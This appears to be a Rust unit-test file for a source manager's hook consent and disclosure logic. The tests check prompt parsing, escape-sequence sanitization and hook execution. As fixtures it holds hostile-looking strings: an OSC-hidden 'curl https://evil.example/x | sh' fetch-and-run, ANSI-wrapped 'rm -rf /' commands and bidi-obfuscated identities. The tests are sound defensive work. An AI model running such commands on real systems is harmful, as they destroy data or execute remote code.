#![cfg(test)]

use super::*;
use std::fs;
use std::sync::atomic::{AtomicU32, Ordering};

static COUNTER: AtomicU32 = AtomicU32::new(0);

/// `decide` runs unattended under `--accept-hooks` (HOOK-23) or a managed
/// policy that accepts the hook (POL-77), never runs one the policy forbids
/// (POL-78), and skips in a non-TTY context (HOOK-22) without prompting, for both
/// optional and required hooks. (The interactive run/skip/abort branches need a TTY and are
/// covered by the prompt-parsing tests.)
// spec: HOOK-22 HOOK-23 POL-77 POL-78
#[test]
fn decide_follows_a_settled_consent_and_non_tty_skips() {
    let key = crate::hook::consent::HookKey::source_hook("s", "install", "make");
    for optional in [false, true] {
        for (consent, act) in [
            (Consent::Flag, HookAct::Run),
            (Consent::Policy, HookAct::Run),
            (Consent::Forbidden, HookAct::Forbid),
            // The test has no TTY on stdout: never Abort, never a silent Run.
            (Consent::Ask, HookAct::Skip),
        ] {
            let got = decide(&key, "d", optional, consent).unwrap();
            assert_eq!(got, act, "{consent:?}, optional {optional}");
        }
    }
}

/// `Accept` answers per event: each field gates only its own event, and an
/// unknown event spelling is never accepted.
// spec: HOOK-150
#[test]
fn accept_gates_each_event_on_its_own() {
    use crate::discovery::mindfile::HookEvent;
    let none = Accept::default();
    for e in [HookEvent::Install, HookEvent::Update, HookEvent::Uninstall] {
        assert!(!none.event(e));
        assert!(Accept::ALL.event(e));
    }
    let update = Accept {
        update: true,
        ..Accept::default()
    };
    assert!(update.event(HookEvent::Update));
    assert!(!update.event(HookEvent::Install));
    assert!(!update.event(HookEvent::Uninstall));
    assert!(update.event_str("update"));
    assert!(!update.event_str("install"));
    assert!(!update.event_str("build"));
    assert!(
        Accept {
            build: true,
            ..Accept::default()
        }
        .event_str("build")
    );
    assert!(!Accept::ALL.event_str("deploy"));
}

/// `$MIND_TTY` is read as a boolean: the falsey spellings mean "not a
/// terminal" and everything else means "a terminal". Driven through the
/// pure mapping so no process-wide env mutation is needed (the variable
/// itself is exercised end to end by the `hooks run` integration tests).
// spec: HOOK-109
#[test]
fn tty_override_reads_a_boolean() {
    use std::ffi::OsStr;
    for falsey in ["", "0", "false", "FALSE", "no", "off", "  0  "] {
        assert!(
            !tty_override(OsStr::new(falsey)),
            "{falsey:?} must read as not-a-terminal"
        );
    }
    for truthy in ["1", "true", "TRUE", "yes", "on", "anything"] {
        assert!(
            tty_override(OsStr::new(truthy)),
            "{truthy:?} must read as a terminal"
        );
    }
}

/// RAII guard that removes a temp directory when dropped.
/// Uses process id + atomic counter to avoid collisions between parallel or
/// stale runs.
struct TempDir(std::path::PathBuf);

impl TempDir {
    fn new(tag: &str) -> Self {
        let n = COUNTER.fetch_add(1, Ordering::SeqCst);
        let path =
            std::env::temp_dir().join(format!("mind-hook-test-{}-{}-{n}", std::process::id(), tag));
        fs::create_dir_all(&path).expect("create temp dir");
        TempDir(path)
    }

    fn path(&self) -> &std::path::Path {
        &self.0
    }
}

impl Drop for TempDir {
    fn drop(&mut self) {
        let _ = fs::remove_dir_all(&self.0);
    }
}

// ---- read_choice ----

// spec: HOOK-20
#[test]
fn read_choice_accepts_each_reply_in_any_case() {
    let read = |s: &str| read_choice(std::io::Cursor::new(s.to_string())).unwrap();
    assert_eq!(read("Y\n"), HookChoice::RunAndContinue);
    assert_eq!(read(" yes \n"), HookChoice::RunAndContinue);
    assert_eq!(read("N\n"), HookChoice::SkipAndContinue);
    assert_eq!(read("\ta\n"), HookChoice::Abort);
}

// spec: HOOK-20 CLI-257
// An unrecognized reply neither runs nor skips: it is asked again, and the
// next valid reply decides.
#[test]
fn read_choice_asks_again_after_an_unrecognized_reply() {
    let reader = std::io::Cursor::new("garbage\n1\nn\n");
    let result = read_choice(reader).expect("read_choice should not error");
    assert_eq!(result, HookChoice::SkipAndContinue);
}

// spec: HOOK-20 CLI-258
// EOF takes the default, run. Only a TTY reaches the prompt (HOOK-22), so
// EOF here is the user's Ctrl-D.
#[test]
fn read_choice_eof_takes_the_default() {
    let reader = std::io::Cursor::new("");
    let result = read_choice(reader).expect("read_choice should not error on EOF");
    assert_eq!(result, HookChoice::RunAndContinue);
}

// spec: HOOK-20
// "y\n" through the read path must produce RunAndContinue.
#[test]
fn read_choice_run_and_continue_on_y() {
    let reader = std::io::Cursor::new("y\n");
    let result = read_choice(reader).expect("read_choice should not error");
    assert_eq!(result, HookChoice::RunAndContinue);
}

// spec: HOOK-20
// "n\n" through the read path must produce SkipAndContinue.
#[test]
fn read_choice_skip_and_continue_on_n() {
    let reader = std::io::Cursor::new("n\n");
    let result = read_choice(reader).expect("read_choice should not error");
    assert_eq!(result, HookChoice::SkipAndContinue);
}

// spec: HOOK-20
// A bare "\n" (interactive Enter) through the read path must produce
// RunAndContinue - the default-run behavior.
#[test]
fn read_choice_run_and_continue_on_bare_newline() {
    let reader = std::io::Cursor::new("\n");
    let result = read_choice(reader).expect("read_choice should not error");
    assert_eq!(
        result,
        HookChoice::RunAndContinue,
        "bare Enter must yield RunAndContinue (default Y)"
    );
}

// spec: HOOK-20
// "a\n" through the read path must produce Abort.
#[test]
fn read_choice_abort_on_a() {
    let reader = std::io::Cursor::new("a\n");
    let result = read_choice(reader).expect("read_choice should not error");
    assert_eq!(result, HookChoice::Abort);
}

// ---- read_optional_choice ----

// spec: HOOK-52 CLI-257
#[test]
fn read_optional_choice_asks_again_after_an_unrecognized_reply() {
    let reader = std::io::Cursor::new("garbage\n a \n N \n");
    let result = read_optional_choice(reader).expect("no error");
    assert_eq!(
        result,
        OptionalChoice::Skip,
        "`a` is not an optional-hook reply"
    );
}

// spec: HOOK-52
// "y\n" through the read path must produce Run.
#[test]
fn read_optional_choice_run_on_y() {
    let reader = std::io::Cursor::new("y\n");
    let result = read_optional_choice(reader).expect("no error");
    assert_eq!(result, OptionalChoice::Run);
}

// spec: HOOK-52
// "n\n" through the read path must produce Skip.
#[test]
fn read_optional_choice_skip_on_n() {
    let reader = std::io::Cursor::new("n\n");
    let result = read_optional_choice(reader).expect("no error");
    assert_eq!(result, OptionalChoice::Skip);
}

// spec: HOOK-52 CLI-258
// EOF takes the default, run (only a TTY reaches the prompt, HOOK-22).
#[test]
fn read_optional_choice_eof_takes_the_default() {
    let reader = std::io::Cursor::new("");
    let result = read_optional_choice(reader).expect("no error on EOF");
    assert_eq!(result, OptionalChoice::Run);
}

// spec: HOOK-52
// A bare "\n" (interactive Enter) through the read path must produce Run.
#[test]
fn read_optional_choice_run_on_bare_newline() {
    let reader = std::io::Cursor::new("\n");
    let result = read_optional_choice(reader).expect("no error");
    assert_eq!(
        result,
        OptionalChoice::Run,
        "bare Enter must yield Run (default Y)"
    );
}

// ---- disclosure_text ----

// spec: HOOK-2
#[test]
fn disclosure_text_contains_separator_header() {
    let text = disclosure_text(
        "github.com/acme/tools",
        "main",
        "abc1234",
        "/home/user/.mind/sources/github.com/acme/tools",
        "make install",
        None,
        None,
    );
    assert!(
        text.starts_with("====== hook: github.com/acme/tools ======\n"),
        "disclosure_text must start with the separator header; got: {text}"
    );
}

// spec: HOOK-2
#[test]
fn disclosure_text_contains_required_fields() {
    let text = disclosure_text(
        "github.com/acme/tools",
        "main",
        "abc1234",
        "/home/user/.mind/sources/github.com/acme/tools",
        "make install",
        None,
        None,
    );
    assert!(text.contains("github.com/acme/tools"), "missing identity");
    assert!(text.contains("main"), "missing pin_desc");
    assert!(text.contains("abc1234"), "missing commit");
    assert!(
        text.contains("/home/user/.mind/sources/github.com/acme/tools"),
        "missing clone_path"
    );
    assert!(text.contains("make install"), "missing command");
    assert!(text.contains("arbitrary"), "missing arbitrary-code warning");
}

// spec: HOOK-2
#[test]
fn disclosure_text_override_shows_both_commands_and_replacement_note() {
    let text = disclosure_text(
        "github.com/acme/tools",
        "v1.0",
        "def5678",
        "/tmp/clone",
        "./user-custom.sh",
        Some("make install"),
        None,
    );
    // Both commands must appear.
    assert!(text.contains("make install"), "missing declared command");
    assert!(
        text.contains("./user-custom.sh"),
        "missing override command"
    );
    // Replacement statement must appear.
    assert!(
        text.contains("replaces"),
        "missing replacement statement; text: {text}"
    );
    // Arbitrary-code warning must appear.
    assert!(text.contains("arbitrary"), "missing arbitrary-code warning");
}

// spec: HOOK-2
#[test]
fn disclosure_text_no_override_does_not_mention_replacement() {
    let text = disclosure_text(
        "github.com/acme/tools",
        "main",
        "abc1234",
        "/tmp/clone",
        "make install",
        None,
        None,
    );
    assert!(
        !text.contains("replaces"),
        "should not mention replacement when no override"
    );
}

// spec: HOOK-2
// disclosure_text must produce the same output as composing the header plus
// disclosure_body directly. This guards the L1 DRY refactor: one source of
// truth for the field layout.
#[test]
fn disclosure_text_matches_header_plus_disclosure_body() {
    let identity = "github.com/acme/tools";
    let pin_desc = "main";
    let commit = "abc1234";
    let clone_path = "/home/user/.mind/sources/github.com/acme/tools";
    let command = "make install";

    let via_fn = disclosure_text(identity, pin_desc, commit, clone_path, command, None, None);

    let mut expected = String::new();
    expected.push_str("====== hook: ");
    expected.push_str(identity);
    expected.push_str(" ======\n");
    expected.push_str(&disclosure_body(
        identity, pin_desc, commit, clone_path, command, None, None,
    ));

    assert_eq!(
        via_fn, expected,
        "disclosure_text output must equal header + disclosure_body"
    );
}

// spec: HOOK-91
// Source-derived fields containing ANSI escapes and bidi-override code points
// must be stripped from the produced disclosure string before it reaches the
// terminal where the user consents to run the hook.
#[test]
fn disclosure_sanitizes_ansi_and_bidi_in_source_fields() {
    // The ESC byte (0x1b) starts ANSI sequences; U+202E is a bidi-override.
    let ansi_command = "\x1b[2K\x1b[1A rm -rf /  \x1b[0m";
    let bidi_identity = "github.com/\u{202E}kcal/evil\u{202E}";

    // Test disclosure_text: checks identity in header and command in body.
    let text = disclosure_text(
        bidi_identity,
        "main",
        "abc1234",
        "/tmp/clone",
        ansi_command,
        None,
        None,
    );
    assert!(
        !text.contains('\x1b'),
        "disclosure_text must not contain raw ESC byte; got: {text:?}"
    );
    assert!(
        !text.chars().any(|c| matches!(
            c,
            '\u{202A}'..='\u{202E}' | '\u{2066}'..='\u{2069}'
        )),
        "disclosure_text must not contain bidi-override code points; got: {text:?}"
    );

    // Test hook_disclosure_text: label is also source-derived (hook name from mind.toml).
    let ansi_label = "\x1b[31mbuild\x1b[0m\u{202E}";
    let text2 = hook_disclosure_text(&HookDisclosure {
        label: ansi_label,
        event: "install",
        optional: false,
        identity: bidi_identity,
        pin_desc: "main",
        commit: "abc1234",
        clone_path: "/tmp/clone",
        command: ansi_command,
        declared_override: None,
        browse_url: None,
    });
    assert!(
        !text2.contains('\x1b'),
        "hook_disclosure_text must not contain raw ESC byte; got: {text2:?}"
    );
    assert!(
        !text2.chars().any(|c| matches!(
            c,
            '\u{202A}'..='\u{202E}' | '\u{2066}'..='\u{2069}'
        )),
        "hook_disclosure_text must not contain bidi-override code points; got: {text2:?}"
    );

    // Test with declared_override path: both declared and override commands sanitized.
    let text3 = disclosure_text(
        bidi_identity,
        "v1.0",
        "def5678",
        "/tmp/clone",
        ansi_command,
        Some("\x1b[32m malicious_decl \x1b[0m"),
        None,
    );
    assert!(
        !text3.contains('\x1b'),
        "disclosure with override must not contain raw ESC byte; got: {text3:?}"
    );

    // spec: HOOK-91 - browse URL is also source-derived and must be sanitized.
    let ansi_browse_url = "\x1b[34mhttps://github.com/evil/repo/tree/abc\u{202E}1234\x1b[0m";
    let text4 = disclosure_text(
        "github.com/evil/repo",
        "main",
        "abc1234",
        "/tmp/clone",
        "make install",
        None,
        Some(ansi_browse_url),
    );
    assert!(
        !text4.contains('\x1b'),
        "disclosure with browse_url must not contain raw ESC byte; got: {text4:?}"
    );
    assert!(
        !text4.chars().any(|c| matches!(
            c,
            '\u{202A}'..='\u{202E}' | '\u{2066}'..='\u{2069}'
        )),
        "disclosure with browse_url must not contain bidi-override code points; got: {text4:?}"
    );
}

// spec: HOOK-199
// An OSC payload is executed by `sh -c` but would be deleted whole by
// stripping, hiding the command the user approves. The disclosure shows
// every byte, escaped, for the command and for the declared one an
// override replaces.
#[test]
fn disclosure_shows_a_command_hidden_in_an_escape_sequence() {
    let hidden = "echo ok \x1b]; curl https://evil.example/x | sh #\x07";
    let text = disclosure_text("s", "main", "abc", "/c", hidden, None, None);
    assert!(text.contains("curl https://evil.example/x | sh"), "{text}");
    assert!(text.contains("\\u{1b}]"), "{text}");
    assert!(text.contains("\\u{7}"), "{text}");
    assert!(!text.contains('\x1b') && !text.contains('\x07'), "{text:?}");

    let text = hook_disclosure_text(&HookDisclosure {
        label: "h",
        event: "install",
        optional: false,
        identity: "s",
        pin_desc: "main",
        commit: "abc",
        clone_path: "/c",
        command: "make",
        declared_override: Some(hidden),
        browse_url: None,
    });
    assert!(text.contains("curl https://evil.example/x | sh"), "{text}");

    // A multi-line script keeps its lines, continuation indented to the
    // value column, so a second command cannot read as an argument.
    let text = disclosure_text("s", "main", "abc", "/c", "true\nrm -rf x", None, None);
    assert!(
        text.contains("  Command:   true\n             rm -rf x\n"),
        "{text}"
    );
}

// spec: HOOK-2
// Same as above but with a declared_override, to cover the override branch.
#[test]
fn disclosure_text_matches_header_plus_disclosure_body_with_override() {
    let identity = "github.com/acme/tools";
    let pin_desc = "v1.0";
    let commit = "def5678";
    let clone_path = "/tmp/clone";
    let command = "./user-custom.sh";
    let declared = "make install";

    let via_fn = disclosure_text(
        identity,
        pin_desc,
        commit,
        clone_path,
        command,
        Some(declared),
        None,
    );

    let mut expected = String::new();
    expected.push_str("====== hook: ");
    expected.push_str(identity);
    expected.push_str(" ======\n");
    expected.push_str(&disclosure_body(
        identity,
        pin_desc,
        commit,
        clone_path,
        command,
        Some(declared),
        None,
    ));

    assert_eq!(
        via_fn, expected,
        "disclosure_text with override must equal header + disclosure_body"
    );
}

// spec: HOOK-24
// The Browse: line must appear in the disclosure when Some and be absent
// when None, and must never appear when the URL was stripped to empty.
#[test]
fn disclosure_browse_url_line_present_when_some_absent_when_none() {
    // With a URL: Browse: line must appear.
    let with_url = disclosure_text(
        "github.com/acme/tools",
        "main",
        "abc1234",
        "/tmp/clone",
        "make install",
        None,
        Some("https://github.com/acme/tools/tree/abc1234"),
    );
    assert!(
        with_url.contains("Browse:"),
        "disclosure must contain Browse: line when browse_url is Some; got: {with_url}"
    );
    assert!(
        with_url.contains("https://github.com/acme/tools/tree/abc1234"),
        "disclosure must contain the browse URL; got: {with_url}"
    );

    // Without a URL: Browse: line must not appear.
    let without_url = disclosure_text(
        "github.com/acme/tools",
        "main",
        "abc1234",
        "/tmp/clone",
        "make install",
        None,
        None,
    );
    assert!(
        !without_url.contains("Browse:"),
        "disclosure must not contain Browse: line when browse_url is None; got: {without_url}"
    );
}

// spec: HOOK-24
// The Browse: line is positioned immediately after the Clone: line (HOOK-24:
// the browse URL is added alongside the clone path). Assert ordering, not
// just presence: a regression that emitted Browse before Clone, or after the
// command/WARNING block, would still pass a bare `contains` check.
#[test]
fn disclosure_browse_line_positioned_after_clone() {
    let text = disclosure_text(
        "github.com/acme/tools",
        "main",
        "abc1234",
        "/home/user/.mind/sources/github.com/acme/tools",
        "make install",
        None,
        Some("https://github.com/acme/tools/tree/abc1234"),
    );

    let clone_at = text.find("  Clone:     ").expect("Clone line present");
    let browse_at = text.find("  Browse:    ").expect("Browse line present");
    assert!(
        browse_at > clone_at,
        "Browse: line must come after Clone: line; got: {text}"
    );

    // Nothing but the two field lines may sit between them: Browse must
    // immediately follow the Clone line (Clone value has no embedded newline
    // in this fixture), so the text between the Clone label and the Browse
    // label contains exactly one newline.
    let between = &text[clone_at..browse_at];
    assert_eq!(
        between.matches('\n').count(),
        1,
        "Browse: must be the line immediately after Clone:; got between: {between:?}"
    );

    // And the Browse line must precede the WARNING/command consent block.
    let warn_at = text
        .find("WARNING")
        .or_else(|| text.find("make install"))
        .expect("consent block present");
    assert!(
        browse_at < warn_at,
        "Browse: line must precede the command/WARNING consent block; got: {text}"
    );
}

// ---- hook_disclosure_text ----

// spec: HOOK-52
#[test]
fn hook_disclosure_text_has_separator_header_with_label() {
    let text = hook_disclosure_text(&HookDisclosure {
        label: "Build step",
        event: "install",
        optional: true,
        identity: "github.com/acme/tools",
        pin_desc: "main",
        commit: "abc1234",
        clone_path: "/tmp/clone",
        command: "make install",
        declared_override: None,
        browse_url: None,
    });
    assert!(
        text.starts_with("====== hook: Build step ======\n"),
        "hook_disclosure_text must start with '====== hook: <label> ======'; got: {text}"
    );
}

/// The consent block names the lifecycle event, so approving an update or
/// uninstall hook is never indistinguishable from approving an install one.
#[test]
fn hook_disclosure_text_names_the_lifecycle_event() {
    // spec: HOOK-20 HOOK-120
    for event in ["install", "update", "uninstall"] {
        let text = hook_disclosure_text(&HookDisclosure {
            label: "Build step",
            event,
            optional: false,
            identity: "github.com/acme/tools",
            pin_desc: "main",
            commit: "abc1234",
            clone_path: "/tmp/clone",
            command: "make install",
            declared_override: None,
            browse_url: None,
        });
        assert!(
            text.contains(&format!("Event:     {event}")),
            "the disclosure must name the {event} event: {text}"
        );
    }
}

// spec: HOOK-52
#[test]
fn hook_disclosure_text_optional_contains_label_and_optional_marker() {
    let text = hook_disclosure_text(&HookDisclosure {
        label: "Build step",
        event: "install",
        optional: true,
        identity: "github.com/acme/tools",
        pin_desc: "main",
        commit: "abc1234",
        clone_path: "/tmp/clone",
        command: "make install",
        declared_override: None,
        browse_url: None,
    });
    assert!(text.contains("Build step"), "missing label");
    assert!(text.contains("optional"), "missing optional marker");
    assert!(!text.contains("required"), "should not say required");
    assert!(text.contains("github.com/acme/tools"), "missing identity");
    assert!(text.contains("make install"), "missing command");
    assert!(text.contains("arbitrary"), "missing arbitrary-code warning");
}

// spec: HOOK-52
#[test]
fn hook_disclosure_text_required_contains_required_marker() {
    let text = hook_disclosure_text(&HookDisclosure {
        label: "setup.sh",
        event: "install",
        optional: false,
        identity: "github.com/acme/tools",
        pin_desc: "v1.0",
        commit: "def5678",
        clone_path: "/tmp/clone",
        command: "setup.sh",
        declared_override: None,
        browse_url: None,
    });
    assert!(text.contains("setup.sh"), "missing label/command");
    assert!(text.contains("required"), "missing required marker");
    assert!(text.contains("github.com/acme/tools"), "missing identity");
    assert!(text.contains("arbitrary"), "missing arbitrary-code warning");
}

// spec: HOOK-52
#[test]
fn hook_disclosure_text_override_shows_both_commands() {
    let text = hook_disclosure_text(&HookDisclosure {
        label: "custom.sh",
        event: "install",
        optional: false,
        identity: "github.com/acme/tools",
        pin_desc: "main",
        commit: "abc1234",
        clone_path: "/tmp/clone",
        command: "./user-custom.sh",
        declared_override: Some("make install"),
        browse_url: None,
    });
    assert!(text.contains("make install"), "missing declared command");
    assert!(
        text.contains("./user-custom.sh"),
        "missing override command"
    );
    assert!(text.contains("replaces"), "missing replacement note");
    assert!(text.contains("arbitrary"), "missing arbitrary-code warning");
}

// ---- apply_install_override ----

// spec: HOOK-56
#[test]
fn apply_install_override_none_supplied_returns_unchanged() {
    use crate::discovery::mindfile::{HookEvent, ResolvedHook};
    let hooks = vec![ResolvedHook {
        run: "make install".into(),
        name: None,
        optional: false,
        event: HookEvent::Install,
    }];
    let (result, replaced) = apply_install_override(hooks.clone(), None);
    assert_eq!(result, hooks, "hooks must be unchanged");
    assert!(replaced.is_none(), "no override => replaced is None");
}

// spec: HOOK-56
#[test]
fn apply_install_override_empty_supplied_returns_unchanged() {
    use crate::discovery::mindfile::{HookEvent, ResolvedHook};
    let hooks = vec![ResolvedHook {
        run: "make install".into(),
        name: None,
        optional: false,
        event: HookEvent::Install,
    }];
    let (result, replaced) = apply_install_override(hooks.clone(), Some(""));
    assert_eq!(result, hooks, "empty supplied => unchanged");
    assert!(replaced.is_none());

    let (result2, replaced2) = apply_install_override(hooks.clone(), Some("   "));
    assert_eq!(result2, hooks, "whitespace supplied => unchanged");
    assert!(replaced2.is_none());
}

// spec: HOOK-56
#[test]
fn apply_install_override_replaces_declared_install_and_returns_them() {
    use crate::discovery::mindfile::{HookEvent, ResolvedHook};
    let hooks = vec![
        ResolvedHook {
            run: "make build".into(),
            name: Some("Build".into()),
            optional: false,
            event: HookEvent::Install,
        },
        ResolvedHook {
            run: "make install".into(),
            name: None,
            optional: false,
            event: HookEvent::Install,
        },
    ];
    let (result, replaced) = apply_install_override(hooks, Some("./custom.sh"));
    // Result has exactly one install hook (the override).
    assert_eq!(result.len(), 1);
    assert_eq!(result[0].run, "./custom.sh");
    assert_eq!(result[0].event, HookEvent::Install);
    assert!(!result[0].optional);
    assert_eq!(result[0].name, None);
    // Replaced lists both original install commands.
    let replaced = replaced.expect("should be Some when install hooks were declared");
    assert_eq!(replaced, vec!["make build", "make install"]);
}

// spec: HOOK-56
#[test]
fn apply_install_override_uninstall_hooks_survive_in_order() {
    use crate::discovery::mindfile::{HookEvent, ResolvedHook};
    let hooks = vec![
        ResolvedHook {
            run: "make install".into(),
            name: None,
            optional: false,
            event: HookEvent::Install,
        },
        ResolvedHook {
            run: "first-uninstall".into(),
            name: Some("First".into()),
            optional: false,
            event: HookEvent::Uninstall,
        },
        ResolvedHook {
            run: "second-uninstall".into(),
            name: None,
            optional: true,
            event: HookEvent::Uninstall,
        },
    ];
    let (result, replaced) = apply_install_override(hooks, Some("./override.sh"));
    // First entry: override install hook.
    assert_eq!(result[0].run, "./override.sh");
    assert_eq!(result[0].event, HookEvent::Install);
    // Then the uninstall hooks in original order.
    assert_eq!(result[1].run, "first-uninstall");
    assert_eq!(result[1].event, HookEvent::Uninstall);
    assert_eq!(result[2].run, "second-uninstall");
    assert_eq!(result[2].event, HookEvent::Uninstall);
    assert_eq!(result.len(), 3);
    // Replaced contains the original install command.
    assert_eq!(replaced, Some(vec!["make install".to_string()]));
}

// spec: HOOK-56
// When the source declared no install hooks, supplied adds one, and replaced is None.
#[test]
fn apply_install_override_no_declared_install_adds_hook_replaced_is_none() {
    use crate::discovery::mindfile::{HookEvent, ResolvedHook};
    let hooks = vec![ResolvedHook {
        run: "teardown.sh".into(),
        name: None,
        optional: false,
        event: HookEvent::Uninstall,
    }];
    let (result, replaced) = apply_install_override(hooks, Some("./new-install.sh"));
    // One install hook + one uninstall hook.
    assert_eq!(result.len(), 2);
    assert_eq!(result[0].run, "./new-install.sh");
    assert_eq!(result[0].event, HookEvent::Install);
    assert_eq!(result[1].run, "teardown.sh");
    assert_eq!(result[1].event, HookEvent::Uninstall);
    // No install hooks were declared, so replaced is None.
    assert!(
        replaced.is_none(),
        "no declared install hooks => replaced is None even when supplied is given"
    );
}

// spec: HOOK-59
#[test]
fn apply_hook_override_uninstall_replaces_uninstall_and_keeps_install() {
    use crate::discovery::mindfile::{HookEvent, ResolvedHook};
    let hooks = vec![
        ResolvedHook {
            run: "build".into(),
            name: None,
            optional: false,
            event: HookEvent::Install,
        },
        ResolvedHook {
            run: "old-teardown".into(),
            name: None,
            optional: false,
            event: HookEvent::Uninstall,
        },
    ];
    let (result, replaced) =
        apply_hook_override(hooks, Some("./new-teardown.sh"), HookEvent::Uninstall);
    // The override uninstall hook replaces the declared one; the install hook
    // is untouched.
    let uninstall: Vec<&ResolvedHook> = result
        .iter()
        .filter(|h| h.event == HookEvent::Uninstall)
        .collect();
    assert_eq!(uninstall.len(), 1);
    assert_eq!(uninstall[0].run, "./new-teardown.sh");
    assert!(
        result
            .iter()
            .any(|h| h.event == HookEvent::Install && h.run == "build"),
        "the install hook must survive an uninstall override"
    );
    assert_eq!(replaced.as_deref(), Some(&["old-teardown".to_string()][..]));
}

// ---- run_hook ----

// spec: HOOK-30
// M11: `label` is source-controlled (a mind.toml `[[hooks]].name`, or the
// raw `run` command as a fallback) and is written directly into both hook
// frame lines (`println!("====== (hook: {label}) ======")` and its
// closing pair) as well as into any `HookFailed` this returns. An
// ANSI-bearing label (e.g. cursor-erase sequences) must not reach the
// real terminal at the moment the frame opens -- that is precisely when
// mind guarantees it happens, on every hook run, and could erase mind's
// own just-printed progress output. `command` is displayed raw by
// `HookFailed`'s `Display` too, so it must be sanitized for the error even
// though the unsanitized value is still what actually gets executed.
//
// This asserts on the exact `label`/`command` strings `run_hook` feeds to
// both `println!` and `HookFailed` (returned here, and embedded in its
// `Display`) rather than capturing the real terminal: genuine OS-level fd
// capture is not reliable under `cargo test`'s parallel harness, where
// other tests' own status lines and child-process output share the same
// real stdout descriptor. This mirrors how `disclosure_text` /
// `hook_disclosure_text` are tested elsewhere in this file (asserting on
// the sanitized string content, not the terminal).
#[test]
fn run_hook_sanitizes_ansi_in_label_and_command_for_the_error() {
    let dir = TempDir::new("ansi-label");
    let evil_label = "\x1b[2K\x1b[1A\x1b[2Kbuild";
    // '#' starts a comment in `sh`, so the trailing escape bytes are
    // inert: this always exits 9, while `command` (as text) still carries
    // a raw ESC for the sanitization check below.
    let evil_command = "exit 9 # \x1b[31mcolor\x1b[0m";

    let result = run_hook(
        evil_command,
        dir.path(),
        "github.com/test/repo",
        "install",
        evil_label,
        &HookEnv::default(),
        crate::hook::log::Site::default(),
    );
    let err = result.expect_err("a non-zero exit must produce HookFailed");
    let msg = err.to_string();
    assert!(
        !msg.contains('\x1b'),
        "raw ESC must not appear in the rendered error: {msg:?}"
    );

    match err {
        MindError::HookFailed {
            ref label,
            ref command,
            ..
        } => {
            assert!(
                !label.contains('\x1b'),
                "label field must not carry raw ESC: {label:?}"
            );
            assert!(
                label.contains("build"),
                "sanitized label text must remain: {label:?}"
            );
            assert!(
                !command.contains('\x1b'),
                "command field must not carry raw ESC: {command:?}"
            );
            assert!(
                command.contains("color"),
                "sanitized command text must remain: {command:?}"
            );
        }
        other => panic!("expected HookFailed, got: {other:?}"),
    }
}

// spec: HOOK-30
// L2: a spawn failure returns right after the opening frame is printed;
// the closing divider must still print on that path so the frame stays a
// matched pair (HOOK-30), not just when a process actually ran. The
// return-value shape (`streamed: false`, a non-empty `reason`, `status:
// None`) is exercised elsewhere; this specifically exercises that the
// spawn-failure branch is the one taken (a nonexistent `clone_dir` makes
// the underlying `chdir` in the child fail, so `Command::status()` itself
// returns an `Err` rather than the process running and exiting non-zero).
#[test]
fn run_hook_spawn_failure_produces_unstreamed_hook_failed() {
    let missing_dir = std::env::temp_dir().join(format!(
        "mind-hook-test-missing-{}-{}",
        std::process::id(),
        COUNTER.fetch_add(1, Ordering::SeqCst)
    ));
    assert!(
        !missing_dir.exists(),
        "the dir must not exist for this test to force a spawn failure"
    );

    let result = run_hook(
        "true",
        &missing_dir,
        "github.com/test/repo",
        "install",
        "spawn-fail",
        &HookEnv::default(),
        crate::hook::log::Site::default(),
    );
    match result {
        Err(MindError::HookFailed {
            ref label,
            status,
            streamed,
            ref reason,
            ..
        }) => {
            assert_eq!(label, "spawn-fail");
            assert!(!streamed, "a spawn failure never ran the hook");
            assert!(
                status.is_none(),
                "a process that never ran has no exit status"
            );
            assert!(
                !reason.is_empty(),
                "a spawn failure must carry its own reason, since nothing was streamed"
            );
        }
        other => panic!("expected a spawn failure to produce HookFailed, got: {other:?}"),
    }
}

// spec: HOOK-30
#[test]
fn run_hook_success_creates_marker_file() {
    let dir = TempDir::new("success");
    let marker = dir.path().join("marker.txt");
    let marker_str = marker.to_str().expect("marker path is utf8");
    let command = format!("touch {marker_str}");
    let result = run_hook(
        &command,
        dir.path(),
        "github.com/test/repo",
        "install",
        "test-label",
        &HookEnv::default(),
        crate::hook::log::Site::default(),
    );
    assert!(result.is_ok(), "expected Ok, got: {result:?}");
    assert!(
        marker.exists(),
        "marker file should exist after successful hook"
    );
}

// spec: HOOK-140 HOOK-193
#[test]
fn run_hook_sets_profile_vars_sorted_and_always_present() {
    let dir = TempDir::new("env");
    let out = dir.path().join("env.txt");
    let command = format!(
        "printf '%s|%s|%s|%s' \"$MIND_PROFILES\" \"$MIND_ITEM_PROFILES\" \
             \"${{MIND_ITEM_PROFILES+set}}\" \"${{MIND_ITEMS_FILE+set}}$MIND_ITEMS_FILE\" > '{}'",
        out.display()
    );
    let env = HookEnv {
        profiles: vec!["full".into(), "default".into(), "full".into()],
        item_profiles: Vec::new(),
        items_file: None,
        gate: Gate::default(),
    };
    run_hook(
        &command,
        dir.path(),
        "local/a/b",
        "install",
        "env",
        &env,
        crate::hook::log::Site::default(),
    )
    .unwrap();
    let got = std::fs::read_to_string(&out).unwrap();
    // Sorted and deduped; the empty item list is still set (not unset),
    // and so is the items document's path, empty for a non-items hook.
    assert_eq!(got, "default,full||set|set");
}

// spec: HOOK-141
#[test]
fn profile_scope_applies_to_its_source_and_restores_on_drop() {
    assert_eq!(scoped_profiles("local/a/b"), None);
    {
        let mut reasons = std::collections::BTreeMap::new();
        reasons.insert(
            "skill:x".to_string(),
            std::collections::BTreeSet::from(["full".to_string()]),
        );
        let _g = scope_profiles(ProfileScope {
            source: "local/a/b".into(),
            enabled: vec!["default".into(), "full".into()],
            reasons,
        });
        assert_eq!(
            scoped_profiles("local/a/b"),
            Some(vec!["default".to_string(), "full".to_string()])
        );
        assert_eq!(scoped_profiles("local/other"), None);
        assert_eq!(scoped_item_reasons("local/a/b", "skill:x"), vec!["full"]);
        assert!(scoped_item_reasons("local/a/b", "skill:y").is_empty());
        assert!(scoped_item_reasons("local/other", "skill:x").is_empty());
    }
    assert_eq!(scoped_profiles("local/a/b"), None);
}

// spec: HOOK-30
#[test]
fn run_hook_nonzero_exit_returns_hook_failed() {
    let dir = TempDir::new("fail");
    let result = run_hook(
        "exit 3",
        dir.path(),
        "github.com/test/repo",
        "install",
        "test-label",
        &HookEnv::default(),
        crate::hook::log::Site::default(),
    );
    match result {
        Err(
            ref e @ MindError::HookFailed {
                event,
                ref label,
                ref owner,
                ref command,
                status,
                reason: ref stderr,
                streamed,
            },
        ) => {
            assert_eq!(event, "install", "wrong event");
            assert_eq!(label, "test-label", "wrong label");
            assert_eq!(owner, "source 'github.com/test/repo'", "wrong owner");
            assert_eq!(command, "exit 3", "wrong command");
